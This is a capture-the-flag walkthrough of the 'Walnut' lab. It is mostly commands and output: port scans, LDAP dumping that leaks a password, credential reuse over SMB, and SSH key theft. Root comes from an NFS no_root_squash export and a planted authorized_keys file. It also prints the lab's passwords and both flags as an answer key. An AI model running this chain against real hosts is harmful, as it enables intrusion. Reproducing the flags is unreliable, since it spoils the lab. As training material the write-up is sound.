# Walnut - Step-by-Step Guide

This is the teaching version of the Walnut engagement. It explains every tool,
command, and decision in the order it happened, so someone can reproduce the
whole chain on an authorized instance of the lab.

- **Target:** 10.0.29.14 (`walnut.local`, NetBIOS `WALNUT`)
- **Platform:** HackSmarter Labs - Walnut (Medium), author TheKeen
- **Attacker:** 10.200.146.154 on `tun0`
- **Date:** 2026-12-19 UTC
- **Author:** Sharat S Unnithan

> This guide is only for authorized lab systems. The target is a disposable
> CTF VM. Do not reuse any of these credentials or techniques against systems
> you do not own or have written permission to test.

---

## 0. Starting point

The lab gives an "assumed breach" credential pair:

```text
username: larryburns
password: IloveMontgommery!
host:     walnut.local
```

Connect the VPN first. In this session the tunnel interface was:

```bash
$ ip -brief addr
lo      UNKNOWN        127.0.0.1/8
eth0    UP             10.0.2.3/24
tun0    UP             10.200.146.154/16
```

`walnut.local` did not resolve in the local resolver, so I used the target IP
directly: `10.0.29.14`.

Create a workspace and evidence folder before touching anything:

```bash
mkdir -p ~/Documents/Walnut/evidence
cd ~/Documents/Walnut
```

---

## 1. Reachability and port scan

### Why

I always confirm the host is alive with ping, but I do not trust ICMP alone.
Then I run a full TCP scan so no service is missed.

### Commands

```bash
ping -c 2 -W 2 10.0.29.14

nmap -Pn -p- -T4 --open -oN evidence/ports.txt 10.0.29.14
```

### Result

```text
64 bytes from 10.0.29.14: icmp_seq=1 ttl=62 time=271 ms

PORT      STATE SERVICE
22/tcp    open  ssh
111/tcp   open  rpcbind
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
2049/tcp  open  nfs
33085/tcp open  unknown
35123/tcp open  unknown
46809/tcp open  unknown
54721/tcp open  unknown
55641/tcp open  unknown

Not shown: 65524 closed tcp ports (reset)
```

### What each flag means

- `-Pn`: do not waste time on host discovery, assume the host is up.
- `-p-`: scan all 65535 TCP ports.
- `-T4`: aggressive timing, reasonable for a LAN/VPN CTF box.
- `--open`: only print open ports.
- `-oN`: save normal-format output for evidence.

The 65524 closed ports returned RST, so they were not filtered. There is no
HTTP port on this box.

---

## 2. Service/version detection

### Why

Knowing the exact daemons tells me which questions to ask: SMB shares, LDAP
base DN, NFS exports, SSH auth methods.

### Command

```bash
nmap -Pn -sV -sC \
  -p22,111,139,389,445,2049,33085,35123,46809,54721,55641 \
  -oN evidence/services.txt 10.0.29.14
```

### Key results

- `22/tcp` - OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
- `111/tcp` - rpcbind, exporting NFS mountd/nlockmgr/status ports
- `139/445` - Samba 4
- `389/tcp` - OpenLDAP 2.2.X-2.3.X
- `2049/tcp` - NFS
- NetBIOS name `WALNUT`; SMB signing enabled but not required

`rpcinfo -p` maps the unknown high ports:

```bash
rpcinfo -p 10.0.29.14
```

```text
100005 1,2,3 33085/tcp mountd
100005 1,2,3 54721/tcp mountd
100005 1,2,3 55641/tcp mountd
100021 1,3,4 35123/tcp nlockmgr
100024 1     46809/tcp status
100003 3,4   2049/tcp  nfs
```

They are RPC support services for NFS, not standalone apps.

---

## 3. Testing the supplied credentials

### 3.1 SSH

`sshpass` was not installed, so I used a small Paramiko script (`ssh_try.py`):

```python
import paramiko, sys
host, user, pw = sys.argv[1], sys.argv[2], sys.argv[3]
c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(host, username=user, password=pw, timeout=15,
          look_for_keys=False, allow_agent=False)
print("LOGIN OK")
```

```bash
python3 evidence/ssh_try.py 10.0.29.14 larryburns 'IloveMontgommery!'
```

Result:

```text
LOGIN FAILED: AuthenticationException Authentication failed.
```

Nmap confirmed SSH offered both `publickey` and `password`:

```bash
nmap -Pn -p22 --script ssh-auth-methods \
  --script-args='ssh.user=larryburns' 10.0.29.14
```

So the rejection was real, not a client/protocol issue.

### 3.2 SMB

```bash
smbclient -L //10.0.29.14 -N
smbclient //10.0.29.14/automation -U 'larryburns%IloveMontgommery!' -m SMB3 -c 'ls'
```

The share list appeared (null session list allowed):

```text
print$      Disk  Printer Drivers
automation  Disk  automation share
IPC$        IPC   IPC Service (walnut server (Samba, Ubuntu))
```

But the share itself was denied:

```text
tree connect failed: NT_STATUS_ACCESS_DENIED
```

`smbmap` showed `0 authenticated session(s)` for both the real password and a
wrong-password control. The supplied credential was not valid for Samba.

A null-session RPC query still leaked one username:

```bash
rpcclient -U '' -N 10.0.29.14 -c 'enumdomusers'
rpcclient -U '' -N 10.0.29.14 -c 'querydominfo; netshareenumall'
```

```text
user:[automation] rid:[0x3e8]
Domain: WORKGROUP
Server: WALNUT
netname: automation
  path: C:\home\automation
```

### 3.3 LDAP - the working service

Anonymous LDAP was disabled:

```bash
ldapsearch -x -H ldap://10.0.29.14 -s base -LLL namingContexts
# ldap_bind: Inappropriate authentication (48)
```

AD-style `cn=larryburns,...` binds failed. OpenLDAP commonly uses
`uid=...,ou=people,...` instead. Trying that worked:

```bash
ldapwhoami -x -H ldap://10.0.29.14 \
  -D 'uid=larryburns,ou=people,dc=walnut,dc=local' \
  -w 'IloveMontgommery!'
```

```text
dn:uid=larryburns,ou=People,dc=walnut,dc=local
```

Control test:

```bash
ldapwhoami -x -H ldap://10.0.29.14 \
  -D 'uid=larryburns,ou=people,dc=walnut,dc=local' \
  -w 'WrongPassword123!'
# ldap_bind: Invalid credentials (49)
```

So the supplied password is valid for LDAP specifically.

---

## 4. LDAP enumeration

### Why

Once I have a valid bind, I dump the full tree and read every attribute. Old
descriptions, comments, and password fields are common leaks.

### Command

```bash
ldapsearch -x -H ldap://10.0.29.14 \
  -D 'uid=larryburns,ou=people,dc=walnut,dc=local' \
  -w 'IloveMontgommery!' \
  -b 'dc=walnut,dc=local' -LLL '*' '+' \
  > evidence/ldap_all.txt
```

### Key output

```ldif
dn: uid=automation,ou=People,dc=walnut,dc=local
uid: automation
uidNumber: 7789
gidNumber: 7789
loginShell: /bin/bash
homeDirectory: /home/automation
description: old pw asdh023incasdahff9 please change pw on all servers
```

The `automation` entry leaked an old plaintext password:

```text
asdh023incasdahff9
```

Other users in the tree: `briangeoff` and `larryburns`. larryburns' entry has
an SSHA `userPassword`; it was not needed.

---

## 5. SMB with the automation password

### Why

The leaked password might be reused for SMB. I already knew Samba had an
`automation` account and an `automation` share.

### Command

```bash
smbclient //10.0.29.14/automation \
  -U 'automation%asdh023incasdahff9' -m SMB3 \
  -c 'recurse ON; prompt OFF; ls'
```

### Listing

```text
.              D
..             D
.bash_history  H
scripts        D
.ssh           DH
.hidden        DH
.cache         DH
.lesshst       H
user.txt       N
.viminfo       H

\scripts
runScript.sh   N
logs           D

\.ssh
id_rsa.pub     N
id_rsa         N
authorized_keys N

\.hidden
b410af005ed0c033fd5e89720fdf2d57
b4d2ab0ea77f3306355ac7b2bcfcd614
af5f60ab1fe78c4a34e37c9cb4cc58b8
4f378611beed879f4f62a43ac18452a9
b4d2ab0ea77f3306355ac7b2bcfcd614.bak
```

Download all interesting files:

```bash
mkdir -p evidence/share_automation
cd evidence/share_automation

smbclient //10.0.29.14/automation \
  -U 'automation%asdh023incasdahff9' -m SMB3 \
  -c 'prompt OFF; recurse ON; \
      get user.txt; get .bash_history; get .viminfo; \
      cd .ssh; get id_rsa; get id_rsa.pub; get authorized_keys; \
      cd ..; cd scripts; get runScript.sh; \
      cd logs; mget *.log; \
      cd ..; cd ..; cd .hidden; mget *'

cat user.txt
# c3dcdda3950b1eca68477ce65da82392
```

That is the **user flag**.

---

## 6. Shell as automation over SSH

### Why

Password auth for automation is disabled in sshd, but the SMB share gave me
the private key.

```bash
chmod 600 evidence/share_automation/id_rsa
ssh -i evidence/share_automation/id_rsa automation@10.0.29.14 'id; hostname'
```

```text
uid=7789(automation) gid=7789(automation) groups=7789(automation)
walnut.local
```

### Basic local enumeration

```bash
id
cat /etc/os-release
sudo -l
crontab -l
ls -la ~/scripts
```

Results:
- Ubuntu 24.04.4 LTS, kernel 6.8.0-138-generic.
- `sudo -l` asked for a password; no sudo rights for automation.
- No crontab for automation.
- `/home/automation/scripts/runScript.sh` is mode `777`.

---

## 7. Pivot with runScript.sh

### The script

```bash
cat /home/automation/scripts/runScript.sh
```

```bash
#!/bin/bash

PARM1="$1"
PARM2=`echo -n "$1" | md5sum | cut -d' ' -f 1`
PARM3="$2"
DATE=`date +%d.%m.%Y-%Hh%m.%S`

su - "$PARM1" -c "$PARM3" < /home/automation/.hidden/"$PARM2" \
  > /home/automation/scripts/logs/"$1"-"$DATE".log
```

### How it works

- `$1` is a local username.
- The script computes `md5($1)` and uses `/home/automation/.hidden/<md5>` as
  the password source for `su`.
- `$2` is the command to execute as that user.
- Output goes to a dated log in `scripts/logs`.

So the files in `.hidden` are the localjob account passwords.

### Match hashes

```bash
for u in localjob1 localjob2 localjob3 localjob4; do
  printf '%-10s %s\n' "$u" "$(echo -n "$u" | md5sum | cut -d' ' -f1)"
done
```

```text
localjob1  4f378611beed879f4f62a43ac18452a9
localjob2  af5f60ab1fe78c4a34e37c9cb4cc58b8
localjob3  b4d2ab0ea77f3306355ac7b2bcfcd614
localjob4  b410af005ed0c033fd5e89720fdf2d57
```

Corresponding `.hidden` content:

```text
localjob1  brYfZknjTirtrPgM8V65
localjob2  cKvFZVPbrxEqCkCLPM70
localjob3  (empty live file; .bak = vyZzRcreRGDjbq9t19Tb)
localjob4  Q8NPUgCvuBQ636tzFBh3
```

`/etc/ssh/sshd_config` has `DenyUsers localjob1 localjob2 localjob3 localjob4`,
so these users cannot SSH directly. `runScript.sh` is the way in.

### Run a command as each user

```bash
cd /home/automation/scripts
for u in localjob1 localjob2 localjob3 localjob4; do
  ./runScript.sh "$u" 'id; sudo -l 2>&1; ls -la ~'
done

# Read the newest logs
ls -lt logs | head
cat "$(ls -t logs | head -1)"
```

- localjob1, localjob2, localjob4: no sudo permissions.
- localjob3: live password file was empty, so the `su` failed.

For localjob3, copy the backup password into the live file (restore during
cleanup):

```bash
cp ~/.hidden/b4d2ab0ea77f3306355ac7b2bcfcd614.bak \
   ~/.hidden/b4d2ab0ea77f3306355ac7b2bcfcd614

cd /home/automation/scripts
./runScript.sh localjob3 \
  "echo vyZzRcreRGDjbq9t19Tb | sudo -S -l 2>&1"

cat "$(ls -t logs | head -1)"
```

Output:

```text
User localjob3 may run the following commands on walnut:
    (ALL) NOPASSWD: /usr/bin/systemctl restart nfs-kernel-server.service
```

---

## 8. Check /etc/exports ACL

### Why

The sudo rule only restarts NFS. To abuse it I need write access to
`/etc/exports`. `ls -la` looked like only root could write:

```bash
ls -la /etc/exports
# -rw-rw-r--+ 1 root root 390 Sep 19  2025 /etc/exports
```

The trailing `+` means an ACL exists. Always run `getfacl` when you see it:

```bash
getfacl /etc/exports
```

```text
# file: etc/exports
# owner: root
# group: root
user::rw-
user:localjob3:rw-
group::r--
mask::rw-
other::r--
```

`localjob3` has read/write access through the ACL.

---

## 9. Root via NFS `no_root_squash`

### 9.1 Add the export and restart NFS

Run as localjob3 through the wrapper:

```bash
cd /home/automation/scripts
./runScript.sh localjob3 \
  "echo '/root *(rw,sync,no_root_squash,no_subtree_check)' >> /etc/exports && \
   sudo /usr/bin/systemctl restart nfs-kernel-server.service"

cat "$(ls -t logs | head -1)"
```

Verify from the attacker:

```bash
showmount -e 10.0.29.14
```

```text
Export list for 10.0.29.14:
/root *
```

### 9.2 Read the root flag with NetExec NFS

NetExec speaks NFS directly and does not need a local root mount:

```bash
nxc nfs 10.0.29.14 --ls /root
nxc nfs 10.0.29.14 --get-file '/root/root.txt' root.txt
cat root.txt
```

```text
[*] Supported NFS versions: (3, 4) (root escape:True)
[+] Successful escape on share: /root
File successfully downloaded from /root/root.txt to root.txt

f42a447b64f431b99d7fe59f65f71bc7
```

This is the **root flag**.

### 9.3 Proof of root shell (optional)

The original `/root/.ssh/authorized_keys` was empty (0 bytes). I generated a
throwaway key, uploaded the public key over NFS, and logged in as root:

```bash
ssh-keygen -t ed25519 -N '' -f /tmp/opencode/walnut_root

# NetExec asks before overwriting an existing file; pipe "yes"
yes | nxc nfs 10.0.29.14 --put-file /tmp/opencode/walnut_root.pub \
  /root/.ssh/authorized_keys

ssh -i /tmp/opencode/walnut_root root@10.0.29.14 \
  'id; hostname; cat /root/root.txt'
```

```text
uid=0(root) gid=0(root) groups=0(root)
walnut.local
f42a447b64f431b99d7fe59f65f71bc7
```

---

## 10. Cleanup

On the target, while still root, restore every modification:

```bash
: > /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
chown root:root /root/.ssh/authorized_keys

sed -i '\|^/root \*(rw,sync,no_root_squash,no_subtree_check)$|d' /etc/exports
systemctl restart nfs-kernel-server.service

rm -f /tmp/linpeas.sh /tmp/scripts_runScript.sh.bak
rm -f /home/automation/scripts/runScript.sh.bak
rm -f /home/automation/scripts/logs/*19.12.2026*

: > /home/automation/.hidden/b4d2ab0ea77f3306355ac7b2bcfcd614
chown automation:automation /home/automation/.hidden/b4d2ab0ea77f3306355ac7b2bcfcd614
chmod 600 /home/automation/.hidden/b4d2ab0ea77f3306355ac7b2bcfcd614
```

From the attacker, verify:

```bash
showmount -e 10.0.29.14        # should show no exports
ssh -i /tmp/opencode/walnut_root root@10.0.29.14 id   # should be denied
ssh -i evidence/automation_id_rsa automation@10.0.29.14 id  # should still work
rm -f /tmp/opencode/walnut_root /tmp/opencode/walnut_root.pub
```

The original contents of both `runScript.sh` scripts are saved in
`evidence/runScript.original.sh` and were restored byte-for-byte.

---

## 11. Command cheat sheet

| Purpose | Command |
| --- | --- |
| Full TCP scan | `nmap -Pn -p- -T4 --open -oN evidence/ports.txt 10.0.29.14` |
| Version scan | `nmap -Pn -sV -sC -p... -oN evidence/services.txt 10.0.29.14` |
| LDAP bind | `ldapwhoami -x -H ldap://10.0.29.14 -D 'uid=larryburns,ou=people,dc=walnut,dc=local' -w 'IloveMontgommery!'` |
| LDAP dump | `ldapsearch -x -H ldap://10.0.29.14 -D 'uid=larryburns,ou=people,dc=walnut,dc=local' -w 'IloveMontgommery!' -b 'dc=walnut,dc=local' -LLL '*' '+'` |
| SMB access | `smbclient //10.0.29.14/automation -U 'automation%asdh023incasdahff9' -m SMB3 -c 'recurse ON; prompt OFF; ls'` |
| SSH as automation | `ssh -i id_rsa automation@10.0.29.14` |
| Pivot users | `./runScript.sh localjob3 'command'` |
| Check ACL | `getfacl /etc/exports` |
| Export root | `echo '/root *(rw,sync,no_root_squash,no_subtree_check)' >> /etc/exports` |
| Restart NFS | `sudo /usr/bin/systemctl restart nfs-kernel-server.service` |
| Read root flag | `nxc nfs 10.0.29.14 --get-file '/root/root.txt' root.txt` |

---

## 12. Answers

| Question | Answer | Source |
| --- | --- | --- |
| What is the user flag? | `c3dcdda3950b1eca68477ce65da82392` | `/home/automation/user.txt` via SMB share `automation` |
| What is the root flag? | `f42a447b64f431b99d7fe59f65f71bc7` | `/root/root.txt` via NFS `no_root_squash` export |

Full plain-text notes: [`Walnut_Walkthrough.txt`](Walnut_Walkthrough.txt)  
Raw logs and outputs: [`evidence/`](evidence/)
